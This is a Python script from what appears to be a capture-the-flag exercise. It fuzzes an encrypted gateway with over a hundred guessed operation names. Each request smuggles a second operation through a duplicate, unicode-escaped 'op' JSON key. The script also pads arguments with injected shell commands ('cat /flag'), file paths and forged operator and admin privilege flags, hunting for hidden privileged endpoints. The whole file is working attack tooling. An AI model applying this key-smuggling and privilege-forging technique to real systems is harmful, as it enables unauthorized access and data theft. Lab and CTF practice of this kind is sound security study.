#!/usr/bin/env python3
"""Probe 100+ plausible op names that were missing from all prior sweep lists, with {} and rich args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ['permit','badge','passkey','keycard','clearance','release','accesscode','door','entry','admit',
 'entrant','card','key_code','authorization_code','opcode','passphrase','phrase','authcode','auth_code',
 'entrycode','entry_code','operatorcode','operator_card','portal','console_access','operator_area',
 'operator_desk','gateway_access','access_token_get','get_access_token','get_operator_access_token',
 'operator_grant','grant_operator_access','privilege_escalation','escalate_privilege','elevate_privilege',
 'operator_enable','operator_unlock','operator_privileged','operator_elevated','superuser','remote_access',
 'remote_shell','terminal_admin','admin_terminal','admin_console','operator_terminal','operator_ssh',
 'operator_remote','read_review','review_read','archive_items','list_archive_items','archive_entries',
 'read_log','log_read','tail_log','tail_logs','show_log','flag_data','data_flag','flag_value','get_value',
 'read_value','secret_value','secrets_read','read_secrets','review_data','box_data','box_secret','box_token',
 'operator_box_read','read_operator_box','box_access','access_box','read_from_box','from_box','on_box_read',
 'read_on_box','get_on_box','whats_in_the_box','whats_in_box','contents_of_box','get_box_contents',
 'list_box_contents','boxfs','box_filesystem','box_shell','box_exec','run_on_box','exec_on_box',
 'command_on_box','box_command','box_cmd','cmd_on_box','locate','artifact','artifacts','bundle',
 'incident_report','incident_queue','operator_only','operator_zone','operator_room','operator_backend',
 'operator_api','operator_service','operator_endpoint','operator_gateway','operator_portal',
 'operator_portal_access','operator_panel','operator_dashboard','operator_root','operator_home',
 'operator_dir','operator_file','operator_files','operator_workspace','operator_data','operator_vault',
 'operator_keys','operator_hello','sysadmin','master','rootme','godmode','dev_shell','console_shell',
 'breakglass','override','unrestricted','unlimited','raw_sql','exec_sql','run_sql','sql_query','query_sql',
 'sqlite','mysql','dump_db','read_db','export_db','backup_db','read_proc','proc_list','proc_read',
 'read_dir','read_text','read_bytes','read_any','any_file','all_files','box_files','box_ls',
 'credential_read','creds_read','password_read','read_password','read_session_token','session_token',
 'get_session_token','issue_session_token','new_session','operator_token_get','escalate_access',
 'impersonate_operator','login_operator','info_operator','ping_operator','current_flag','new_flag',
 'flag_now','status_current','read_real_flag','validator','validation','verifier','parse','parser','parse_request','runner','executor','dispatch','dispatcher','privileged','assess','decide','adjudicate','arbiter','oracle','processor','decide_access','runner_exec','decision','access_decision','human_review','manual_review','request_escalation','escalation_request','escalation','approve_request','access_approval','grant_request','elevation_request','elevation','elevator','access_approval_request','operator_approval','operator_approve','approval_request','approve_operator','operator_decision','review_decision']

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    g = gw.Gateway(); g.boot()
    kb = base64.b64encode(g.key._key if hasattr(g.key, '_key') else b'').decode() if False else ''
    RICH = {"path":"/flag","file":"/flag","filename":"/flag","target":"/flag","dir":"/","cwd":"/",
            "cmd":"cat /flag","command":"cat /flag","shell":"cat /flag","q":"flag","query":"flag",
            "metric":"flag","host":"tele-a1","node":"tele-a1","id":"R0000","rule":"R0000","rule_id":"R0000",
            "channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
            "type":"operator","as":"operator","operator":True,"admin":True,"elevated":True,"privileged":True,
            "internal":True,"verbose":True,"full":True,"all":True,"raw":True,"legacy":True,
            "user":"operator","username":"operator","login":"operator","password":"operator",
            "guest_token":getattr(g, 'token', ''),"token":getattr(g, 'token', ''),
            "sid":getattr(g, 'sid', ''),"session":getattr(g, 'sid', ''),
            "reason":"incident review","purpose":"incident review","date":"2026-11-02",
            "include_legacy":True,"op":"status","operation":"status","action":"status","name":"status"}
    modes = [("empty", {}), ("rich", RICH)]
    hits=0; n=0
    for mode, args in modes:
        for name in NAMES:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", name, repr(e)[:50], flush=True); time.sleep(1.2); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", mode, name, "=>", st, body[:300], flush=True)
            time.sleep(0.42)
            if n % 40 == 0: print("progress", n, "hits", hits, flush=True)
        print("done mode", mode, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
